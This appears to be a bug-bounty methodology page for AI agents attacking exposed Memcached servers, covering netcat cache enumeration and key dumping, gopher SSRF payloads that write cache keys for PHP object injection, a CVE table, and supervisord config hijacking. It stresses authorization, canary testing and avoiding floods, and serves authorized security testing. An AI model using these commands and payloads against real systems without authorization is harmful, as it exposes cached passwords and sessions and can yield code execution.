---
technology: "Memcached"
kind: bug-bounty-methodology
audience: ai-agent
family: databases
version: "1.1"
source: "corpus-mined (7 writeups, pass 1 2026-11-12) + upstream-verified (memcached man page/README, docs.memcached.org, Debian security tracker, NVD, Red Hat CVE pages, oss-sec)"
provenance: "corpus-grounded: 7 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger. Enrichment 2026-12-02 (expand-to-FastAPI-standard): added triage table, deepened phases with expected-output/decision/evidence, added VULNERABLE/SECURE config and app pairs, noise/scope discipline, proxy + TLS/SASL surface, coverage closeout, and a References verification trail. Sources consulted: docs.memcached.org (meta protocol, proxy, TLS feature pages), memcached man page (manpages.debian.org), Red Hat CVE-2026-47783/47784, Rapid7/Red Hat Bugzilla CVE-2023-46852/46853, oss-sec 1.6.42 release note (2026-05-18). CVE table facts re-verified; no prior rows altered."
last-refresh: "2026-12-02"
---

# Memcached bug-bounty methodology

Companion overview: [[memcached]].

**Scope and audience.** Offensive operators and the agents assisting them, under written authorization, respecting program rules of engagement. Memcached has no authentication in its base configuration, so *reachability is the vulnerability* — which also means the lines between "proving a finding" and "abusing the data" and "launching a DoS" are thin and easy to cross by accident. Every technique below is single-request or low-volume, reads only what the proof needs, and gates every state-changing or amplifying action explicitly. The UDP amplification surface (Phase 4) is a weapon; you characterize it, you never fire it.

## Where the money is (triage priority)

The payouts are not in CVEs. The protocol is a feature-level compromise: an exposed port hands over the cache. Work top-down on a fresh target.

| Priority | Class | Typical shape | Typical severity |
|---|---|---|---|
| 1 | **Unauthenticated cache disclosure** | Reachable 11211 answers `stats`/`version`; `cachedump`/`metadump` walks keys; `get` reads cached passwords, session blobs, reset tokens | High–Critical (depends on data) |
| 2 | **SSRF → cache write (poison / object injection)** | App fetches attacker URLs with a memcached backend; gopher `set` poisons a key the app later trusts or `unserialize`s | High–Critical (RCE if a gadget chain exists) |
| 3 | **Credential/secret reuse from cached data** | Plaintext creds or tokens read in (1) authenticate elsewhere → lateral movement | Critical (chained) |
| 4 | **Config / host-adjacent surface** | `memcached.ini` / supervisord program entries writable; `MEMCACHED_*` env + key prefixes; service runs as a useful user | High (foothold-dependent) |
| 5 | **Binary-protocol / SASL memory-safety CVEs** | `-B binary` or SASL listener on a vulnerable build (2016-87xx) | Critical (RCE) but version-gated and rare |
| 6 | **Proxy-mode memory-safety CVEs** | `-o proxy_config=...` listener before 1.6.22 | High–Critical, narrow exposure |
| 7 | **SASL timing side channels** | SASL enabled on < 1.6.42 → username/password inference | Medium–High, needs SASL on |
| 8 | **UDP amplification** | Pre-1.5.6 with UDP open → DRDoS reflector | High as a *reported exposure*; never exercised at volume |

Posture decides everything. **Direct** reach to the port → Phases 0–2 (enumerate and read). **Pivot** via SSRF → Phase 3 (write through the app). **Adjacent** host access → Phase 5 (config riding, env harvest). The CVE table (Phase 4) matters mainly for binary/SASL/proxy deployments and for writing the impact statement.

## Phase 0 — Recon and banner

**Precondition:** TCP reachability to 11211 (or the operator's chosen port — proxy and tagged listeners often sit on 11212+). From the internet this is rare and usually a misconfiguration; from an internal foothold it is the common, high-yield case.

```
11211/tcp open  memcached
```
Netcat is the whole client. Grab version first — it gates the CVE table in Phase 4:

```
nc 198.51.100.x 11211
version                 → VERSION 1.4.15
stats                   → STAT version ... (same info inside the block, END terminates)
quit
```

Decision points from the banner:

- **You get a `VERSION`/`STAT` reply on plain ASCII** → no auth; you own the cache. Go to Phase 1. This single response *is* the core finding; capture it verbatim.
- **No reply, connection stays open, `-B binary` in the process list** → binary protocol and/or SASL in play. Plain-ASCII probes won't talk; move to Phase 2 tooling and the binary/SASL CVE rows.
- **`ERROR`/auth challenge** → SASL is on (`-S`). Note the version — SASL deployments are where the auth-bypass and timing CVEs (Phase 4) apply.
- **TLS listener** (1.5.13+ with `-Z`/`--enable-ssl`) → a plain `nc` gets nothing readable; retry with `openssl s_client -connect 198.51.100.x:11211` then speak ASCII inside the TLS session. `ssl_verify_mode` defaults to **0 (None)**, so the server rarely demands a client certificate — TLS here is channel encryption, not access control.

```
openssl s_client -quiet -connect 198.51.100.x:11211   # then: version / stats / quit
```

Check UDP 11211 too on anything older than 1.5.6 (`nmap -sU -p 11211 --script memcached-info 198.51.100.x`) — a UDP responder is both a walk-in cache and an amplifier (Phase 4; characterize, do not exercise).

**Evidence to capture:** the exact `version`/`stats` block (proves no-auth reachability and fixes the version for CVE gating), the source you reached it from (internal host / SSRF / internet), and whether the listener is plain / SASL / TLS. One connection is enough; do not loop `stats` or hammer the port.

## Phase 1 — Enumeration: the stats family

Slab model: keys are stored in size classes (slabs). Enumerate classes → items → keys → values:

```
stats                     # daemon info: version, uptime, curr_items, total sizes
stats slabs               # per-class chunk sizes and counters  → identifies slab class IDs
stats items               # items per class: ITEM counts, age  → class IDs holding data
stats cachedump 1 0       # list keys in slab class 1 (0 = all); key names + sizes
stats cachedump 16 1000   # a busy class from your stats-items output
get passwd                # read a key's value
get <any key seen in cachedump>
quit
```
Expected output shape — `stats items` tells you which classes hold data, then dump them:

```
STAT items:1:number 3
STAT items:16:number 420
...
END
stats cachedump 16 100    → ITEM user_session_abc123 [812 b; 1699999999 s]
                            ITEM pwreset_tok_9f2 [64 b; ...]
                            END
get user_session_abc123   → VALUE user_session_abc123 0 812  <812 bytes>  END
```

Notes from the field: `stats cachedump` is the money command — key names alone leak internal hostnames, user names, token shapes; values frequently hold plaintext passwords and session blobs. Expect cleartext credentials usable for lateral movement. If cachedump returns nothing, try each class ID from `stats items`; if the operator set `-X`, dumping is disabled server-side — fall back to guessing keys from app source (`grep -r "memcache\|->get\|->set" /var/www`) and `get` those directly.

**The modern enumeration path (1.4.31+): `lru_crawler metadump`.** `stats cachedump` is legacy, capped (~1 MB per class, newest items only) and silent on larger caches. The LRU crawler walks *every* item asynchronously and prints key + metadata — this is what `memcached-tool <host> dump` uses under the hood:

```
lru_crawler metadump all   → key=user_session_abc123 exp=1699999999 la=1699... cas=42 fetch=yes cls=16 size=812
                             key=pwreset_tok_9f2 exp=...
                             END
lru_crawler metadump 16    # single slab class
```
Decision point: **if `cachedump` is empty but `metadump` lists keys, use `metadump` — it is more complete.** Both are gated by the same switch: `-X`/`--disable-dumping` kills `stats cachedump` *and* `lru_crawler metadump`. Its presence means the operator deliberately blinded enumeration; pivot to key-guessing from app source (Phase 2) and `get`/`mg` known keys directly.

**Meta protocol (1.6+), when ASCII `get`/`stats` are filtered or you want base64-safe keys.** The two-character verbs work on any modern daemon: `mg <key> v` reads a value (add `v` or `get` returns nothing), `ms`/`md` write/delete, `mn` terminates a pipeline, `me <key>` dumps one item's metadata. The `b` flag means the key is base64 — handy when a WAF or SSRF filter trips on literal key characters:

```
mg 44OG44K544OI v k b    → VA 2 k44OG44K544OI b  <value>   # base64 key, value + key echoed back
me user_session_abc123   → ME user_session_abc123 ...       # single-key metadata, even where dumping is on
```

Non-interactive one-liners: `echo -e "stats items\r" | nc -q1 198.51.100.x 11211`; `echo -e "lru_crawler metadump all\r" | nc -q2 198.51.100.x 11211`.

**Evidence to capture:** the class map (`stats items`), a *representative* key list (not the whole cache), and one or two `get` bodies that demonstrate sensitive content — redacted to the minimum that proves the class (a password field name + masked value, a session structure). Report "N keys enumerated including `<classes of secret>`", not a full dump. Dumping an entire production cache is data exfiltration and usually out of scope even on a permissive program — enumerate, sample, stop.

## Phase 2 — Client tooling (when you can install)

**Precondition:** you can install packages (own foothold) or already have the tools. On a target you do not control, stick to netcat — do not install software on someone else's host.

```
apt-get install libmemcached-tools
memccat --servers=198.51.100.x <key>        # read values like the app does
memcdump --servers=198.51.100.x             # key enumeration (uses lru_crawler metadump)
memcstat --servers=198.51.100.x             # stats without the raw protocol
```
`memcdump` walks the same crawler path as `lru_crawler metadump`, so `-X` disables it too; its silence corroborates server-side dumping being off rather than an empty cache.

PHP/app-side evidence to look for with host access: `new Memcached()`, `OPT_BINARY_PROTOCOL`, `MEMCACHED_HOST=127.0.0.1` env, `memcache://127.0.0.1:11211/?timeout=60&prefix=xct_` cache-location strings — the prefix tells you the exact key namespace to `get`/poison. The **key prefix is the single most useful artifact** when dumping is disabled: it converts "I can't enumerate" into "I know exactly which keys exist" (`<prefix>` + the app's deterministic key scheme, e.g. `sess_`, `cache_`, user IDs). Grep for it:

```
grep -rInE "prefix|OPT_PREFIX_KEY|->getMulti|->get\(|->set\(" /var/www 2>/dev/null
```

**Evidence to capture:** the client config line (host, port, prefix, binary vs ascii), and how it maps to keys you can read. This bridges Phase 1 (what's in the cache) to Phase 3 (what the app will trust on read-back).

## Phase 3 — SSRF pivot: writing through the app (gopher)

**Precondition:** an SSRF primitive in the app that (a) reaches the cache host:port and (b) passes raw CRLF bytes. gopher:// is the classic carrier because its `_%0d%0a` encodes arbitrary line-oriented protocol. When the target app fetches URLs you control (feed fetchers, preview generators, "custom feed URL" inputs, webhook/importers) and its cache backend is memcached, you can write arbitrary keys *as the app*:

```
gopher://127.0.0.1:11211/_%0d%0aset SpyD3r 4 0 98%0d%0a<98 bytes of payload>%0d%0a
gopher://2130706433:11211/_%0d%0a...        # 2130706433 = 127.0.0.1 in decimal (defeats naive filters)
```
Decode of the URL-encoded stream: `set <key> <flags> <exptime> <bytes>\r\n<data>\r\n`. The byte count must match the payload exactly or memcached replies `CLIENT_ERROR bad data chunk` — this is the #1 cause of a "working" SSRF that silently does nothing.

**Flags carry serialization intent, and the value is client-specific.** The number after the key is the client-interpreted flags field. The PHP `Memcache` extension sets a bit for serialized PHP data; `Memcached` (libmemcached) uses its own flag scheme, and other stacks (Python `pickle`, Ruby `Marshal`, Java serialization) each have their own. The exploit is the same shape regardless: if the app's read path deserializes the cached blob, you write a serialized payload and the app instantiates it on the next cache hit. Match the flag to the *target client's* convention (read it from Phase 2 source), not to a fixed constant.

```python
# VULNERABLE (PHP) — cache value fed straight to unserialize → object injection on cache hit
$data = $memcache->get($key);
$obj  = unserialize($data);        # attacker-written O:14:"ClassName":... → __wakeup/__destruct gadget → RCE

# SECURE — cache serialized/deserialized with a non-executing codec, or integrity-checked
$data = $memcache->get($key);
$obj  = json_decode($data, true);  // data-only; no object instantiation
// or: unserialize($data, ['allowed_classes' => false])  // PHP 7+: reject object graphs
// or: verify an HMAC the app set at write time before trusting cached bytes
```

**Canary first — always.** Before launching an object-injection payload, prove the write primitive with a harmless key and confirm the app reads it back:

```
# 1. set a canary through the SSRF
gopher://127.0.0.1:11211/_%0d%0aset canary_zzz 0 0 5%0d%0ahello%0d%0a
# 2. independently read it to confirm the write landed (direct nc if you have reach, else app behavior)
get canary_zzz    → VALUE canary_zzz 0 5  hello  END
# 3. only then: overwrite a key the app actually trusts (session, cached object) with the real payload
```
Decision points: a successful canary but no object instantiation → the app doesn't deserialize that key (poison a different, deserialized key, or pivot to session fixation / cache poisoning of rendered content instead of RCE). No canary read-back → the SSRF isn't reaching the cache (wrong host/port, byte-count mismatch, or the carrier scheme is filtered). **State-changing gate:** overwriting a live production key (a real user's session, a cached auth decision) changes application state for real users — treat it as a state-changing action, use your own account's keys where possible, and get explicit go-ahead before poisoning shared keys.

Builder: Gopherus generates memcached gopher payloads (and the same technique ports to `tftp://`, `dict://` carriers where gopher is filtered). Any SSRF primitive that passes raw CRLF works — gopher is just the most convenient URL scheme for it. The meta-protocol `ms` verb with a base64 `b` key (Phase 1) is an alternate write form when a filter trips on the literal word `set`.

**Evidence to capture:** the SSRF request that delivered the write, the canary read-back proving the primitive, and — for object injection — the minimal proof of execution (a DNS/HTTP callback from the gadget, not a destructive command). Report the chain: SSRF → cache write → deserialize sink → impact. Never ship a payload that damages data to prove the point; a callback canary is sufficient.

## Phase 4 — Version-gated CVE table (verified upstream)

| CVE | Versions | Bug | Use |
|---|---|---|---|
| CVE-2009-1255 | <1.2.8 (+MemcacheDB 1.2.0) | `stats maps` leaks `/proc/self/maps`, `stats malloc` leaks allocation stats | ASLR defeat / recon (info disclosure) |
| CVE-2009-1494 | 1.2.8 | process_stat memory-allocation disclosure | recon |
| CVE-2013-7239 | <1.4.17 | SASL bypass: invalid request with SASL creds, then a second request with wrong creds is accepted | auth bypass when SASL is actually on |
| CVE-2013-0179 | 1.4.4–<1.4.17 | bin-delete in verbose mode → buffer over-read on stderr | DoS |
| CVE-2016-8704/8705/8706 | ≤1.4.33 (binary protocol; Talos confirmed 1.4.31–1.4.33) | integer overflow → heap overflow in bin append/prepend, update, SASL commands | RCE against binary-protocol listeners |
| CVE-2017-9951 | <1.4.39 | incomplete fix of 8705, heap over-read in try_read_command | DoS/info |
| CVE-2018-1000127 | <1.4.37 | integer overflow in items.c item_free | corruption/DoS |
| CVE-2018-1000115 | 1.5.5 and earlier with UDP | UDP amplification up to 1:50,000 (`stats`/`version` replies) | DRDoS; fixed 1.5.6 by disabling UDP default |
| CVE-2019-11596 | <1.5.14 | NULL deref parsing `lru mode`/`lru temp_ttl` | DoS |
| CVE-2023-46852 | proxy mode, <1.6.22 | heap buffer overflow in multiget when many spaces follow `get` (CWE-120) | DoS / possible RCE against proxy listeners |
| CVE-2023-46853 | proxy mode, <1.6.22 | off-by-one processing proxy requests with a bare `\n` instead of CRLF | memory corruption / DoS on proxy listeners |
| CVE-2026-47783 | SASL enabled, <1.6.42 | timing side channel in SASL password-DB auth → **username enumeration** (CWE-208) | recon against SASL deployments |
| CVE-2026-47784 | SASL enabled, <1.6.42 | timing side channel in SASL password verification → infer password data | credential inference against SASL deployments |

Proxy mode is a build/run opt-in (`--enable-proxy`, run with `-o proxy_config=...`), not on by default — so the 2023 rows apply only to the minority of deployments running the built-in proxy, usually on a non-standard port. 1.6.42 (2026-05-18, "major security-focused release") bundled the SASL timing fixes with several crash fixes (binary-protocol crash, auth crash on a huge token, proxy `match_res` parse check, proxy 0-length underflow); upstream assigned no CVEs to the crash items, so treat "running < 1.6.42" as the gate rather than chasing individual IDs.

Operationally: pure-ASCII-reachable instances rarely *need* a CVE — the protocol is a feature-level compromise, and the walk-in disclosure (Phases 1–2) outscores any memory-safety bug. CVE work matters for **binary-protocol** deployments (2016-87xx RCE), **SASL** deployments (2013-7239 bypass; 2026-4778x timing — but these need SASL actually enabled, which most exposed instances are not), **proxy** deployments (2023-468xx), and for impact statements (UDP amplifier). The timing CVEs are low-yield in practice: if SASL is on you usually can't reach `stats` anyway, and the inference is slow and noisy — note the version gap, don't build a timing oracle at request volume.

## Phase 5 — Config-side attacks (host access)

- supervisord/ini program definitions (`memcached.ini` with `[program:memcached]`): if you own the containing directory, rename the original and drop your own ini pointing `command=` at a script — rides the next supervisord reload as the service user. **State-changing:** this executes code; gate it on explicit authorization and confirm the reload path before touching the file.
- `ps aux | grep memcached`: read runtime flags before wasting probes on disabled surfaces — this is pure recon, do it first on any host access:

| Flag | Meaning | What it tells you |
|---|---|---|
| `-l <addr>` | bind address | `127.0.0.1` = internal-only; `0.0.0.0`/absent = all interfaces (the classic exposure) |
| `-p` / `-U` | TCP / UDP port | `-U 0` = UDP off (no amplifier); non-zero on <1.5.6 = reflector |
| `-S` | SASL on | auth required; the 2013-7239 and 2026-4778x rows apply |
| `-X` | dumping disabled | `cachedump` + `metadump` are dead; pivot to key-guessing |
| `-B binary\|ascii\|auto` | protocol | `binary` → 2016-87xx RCE surface |
| `-Z` / `--enable-ssl` | TLS listener | speak ASCII inside `openssl s_client`; check `ssl_verify_mode` |
| `-o proxy_config=...` | proxy mode | 2023-468xx surface; find the Lua route config |
| `-m` / `-c` | memory / max conns | impact sizing, not a vuln |

- `stats settings` returns the same picture over the wire when you don't have a shell — it lists `maxbytes`, `tcpport`, `udpport`, `auth_enabled_sasl`, `ssl_*`, and whether dumping is disabled. Read it instead of guessing.
- Harvest `MEMCACHED_*` env and cache-location strings (Phase 2) — the key prefix is the namespace for `get`/poison even when dumping is off.

### VULNERABLE / SECURE — the launch line

The entire memcached security model is the launch flags; most findings are a one-line deployment defect. Report the fix as the flag, not a code change.

```
# VULNERABLE — all-interfaces bind, no auth, UDP amplifier live, dumping on
memcached -m 2048 -p 11211 -U 11211
#  ↑ binds 0.0.0.0 by default: reachability == full cache disclosure; UDP enables 1:50,000 DRDoS

# SECURE — loopback (or private) bind, UDP off, dumping disabled, SASL/TLS if multi-tenant
memcached -m 2048 -l 127.0.0.1 -p 11211 -U 0 -X
#  -l 127.0.0.1  only the local app reaches it      -U 0  no UDP reflector
#  -X            no stats cachedump / lru_crawler metadump
#  add -S (SASL) and -Z -o ssl_chain_cert=...,ssl_key=... when the segment isn't trusted
```

The man page itself states binding is "the only way to secure the installation" — there is no per-key ACL, no default auth. An all-interfaces bind reachable from outside the app's host is the finding; everything in Phases 1–2 is its consequence. If you see `-X` or `-l 127.0.0.1` in `ps`, the operator understood the model — adjust expectations and look for the app-integration (Phase 3) and host-adjacent (above) surfaces instead.

## Noise and scope discipline — what NOT to do at volume

Memcached's surfaces are unusually easy to over-exploit. Keep the engagement clean:

- **Do not exercise the UDP amplifier.** CVE-2018-1000115 lets a spoofed-source `stats`/`get` turn into a ~50,000× reflected flood at a third party. Sending *one* UDP `stats` to confirm the responder answers is characterization; sending it with a spoofed source, or in a loop, is launching a DRDoS attack against someone else. Report the exposure (version + UDP open), never the attack.
- **Do not dump the whole cache.** Enumerate classes, sample enough keys to prove the data classes present, stop. A full `metadump` + `get` sweep of a production cache is bulk exfiltration of (often) personal data — out of scope on nearly every program, and it moves hot keys through the LRU, perturbing the app.
- **Do not build a timing oracle.** The 2026 SASL timing CVEs are real but require many thousands of carefully-timed requests to extract anything. That volume is both noisy and, against a production auth path, abusive. Note the version gap as the finding.
- **Do not poison shared keys speculatively.** Overwriting a live session or a cached auth decision affects real users. Use your own account's keys, canary first, and gate any shared-key write on explicit authorization.
- **Do not flood to prove a DoS.** The memory-safety and NULL-deref CVEs crash the daemon — demonstrate reachability + version, don't actually crash a production service.
- **One connection, few requests.** Everything in Phases 0–2 is achievable in a handful of lines over a single netcat session. There is no reason to hammer the port; volume here buys nothing but detection and collateral.

## Decision summary

| You have | Move |
|---|---|
| Direct 11211 reach | Phase 1 stats → `cachedump`/`metadump` ladder → `get` the sensitive classes (sample, don't sweep) |
| cachedump disabled (`-X`) | both dump paths dead → Phase 2 key-guessing from app source + prefix |
| SSRF in an app with memcache backend | Phase 3 gopher `set` → canary first → serialized payload matched to the client's flags |
| SASL errors / `-S` in `ps` | version-gate: CVE-2013-7239 bypass; 2026-4778x timing (note, don't oracle); binary-protocol RCE set if version fits |
| Proxy listener (`-o proxy_config`) | version-gate <1.6.22 → 2023-468xx; else enumerate backend pools from the Lua config |
| TLS listener (`-Z`) | `openssl s_client` then ASCII inside; `ssl_verify_mode 0` = no client-cert gate |
| Host shell | Phase 5 config riding; read `ps`/`stats settings`; harvest `MEMCACHED_*` env and prefixes |

## Tool map (named in prose)

netcat/ncat (the native client), `openssl s_client` (ASCII inside a TLS listener), libmemcached-tools (memccat, memcdump, memcstat), `memcached-tool <host> dump` (metadump-based key dump), Gopherus for gopher payload generation, Burp/curl for SSRF delivery, nmap service detection + `memcached-info` NSE script for 11211 fingerprinting.

## Coverage closeout — falsifiable claims

Frame "done" as claims you actively tried to *disprove*. A claim you attacked and could not break is evidence; a ticked checklist is not. Record the method, what you sent, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| The port answers `stats`/`version` without auth | `version` returns nothing, errors, or demands SASL (`-S`) on every reachable interface |
| Keys are enumerable | both `stats cachedump` (all class IDs from `stats items`) **and** `lru_crawler metadump all` return nothing → `-X` is set |
| Cached values hold secrets | sampled `get`/`mg` of the populated classes shows only non-sensitive app data |
| The cache is reachable from outside its app host | bind is `-l 127.0.0.1`/private and no path (direct or SSRF) reaches it |
| An app SSRF can write cache keys | a canary `set` never reads back through any carrier (gopher/dict/tftp) — the primitive doesn't reach 11211 |
| A written key is deserialized into an object | the app's read path uses a data-only codec (json), rejects object graphs, or integrity-checks before trust |
| A version-gated memory-safety/RCE CVE applies | `version` is at/above the fixed release for the protocol actually exposed (ascii/binary/proxy) |
| The instance is a usable UDP amplifier | `-U 0`, or version ≥ 1.5.6 with UDP off by default, or UDP 11211 filtered |

Two claims you usually cannot close from outside: whether cached data is *also* at rest unencrypted (needs host access), and whether the segment between app and cache is plaintext (needs authorized passive capture — name it as a deployment requirement on the operator, not a property you verified). The residual-risk line that stays honest: "reachable + no auth" is the whole model — if you proved reachability you proved the exposure; if you could not reach it, you proved only *your* vantage can't, not that no vantage can.

## References

Primary sources consulted during enrichment (2026-12-02); facts above are grounded in these. CVE rows older than ~1 year carry one line of context by design — the methods, not the CVE archaeology, are the product.

- memcached man page (`-l`, `-U`, `-S`, `-X`/`--disable-dumping`, `-B`, `-Z`) — https://manpages.debian.org/unstable/memcached/memcached.1.en.html
- Meta text protocol (`mg`/`ms`/`md`/`mn`/`me`, base64 `b` flag) — https://docs.memcached.org/protocols/meta/
- Basic text protocol (`get`/`set`/`stats`, `lru_crawler metadump`) — https://docs.memcached.org/protocols/basic/
- Built-in proxy feature (1.6.23+, `--enable-proxy`, `-o proxy_config=,proxy_arg=`) — https://docs.memcached.org/features/proxy/
- TLS feature (1.5.13+, `--enable-tls`, `-Z`/`--enable-ssl`, `ssl_verify_mode` default 0) — https://docs.memcached.org/features/tls/
- CVE-2023-46852 (proxy multiget buffer overflow, fixed 1.6.22) — https://www.rapid7.com/db/vulnerabilities/cve-2023-46852/ ; Red Hat Bugzilla 2246948 — https://bugzilla.redhat.com/show_bug.cgi?id=2246948
- CVE-2023-46853 (proxy off-by-one, bare-newline, fixed 1.6.22) — Red Hat Bugzilla 2246951 — https://bugzilla.redhat.com/show_bug.cgi?id=2246951
- CVE-2026-47783 (SASL timing side channel → username enumeration, CWE-208) — https://access.redhat.com/security/cve/CVE-2026-47783
- CVE-2026-47784 (SASL password-verification timing side channel) — https://access.redhat.com/security/cve/CVE-2026-47784
- memcached 1.6.42 release note, "major security-focused release" (SASL timing + crash fixes), oss-sec 2026-05-19 — https://seclists.org/oss-sec/2026/q2/604
- Legacy CVE rows (2009–2019) re-checked against NVD and the Debian security tracker — https://security-tracker.debian.org/tracker/source-package/memcached
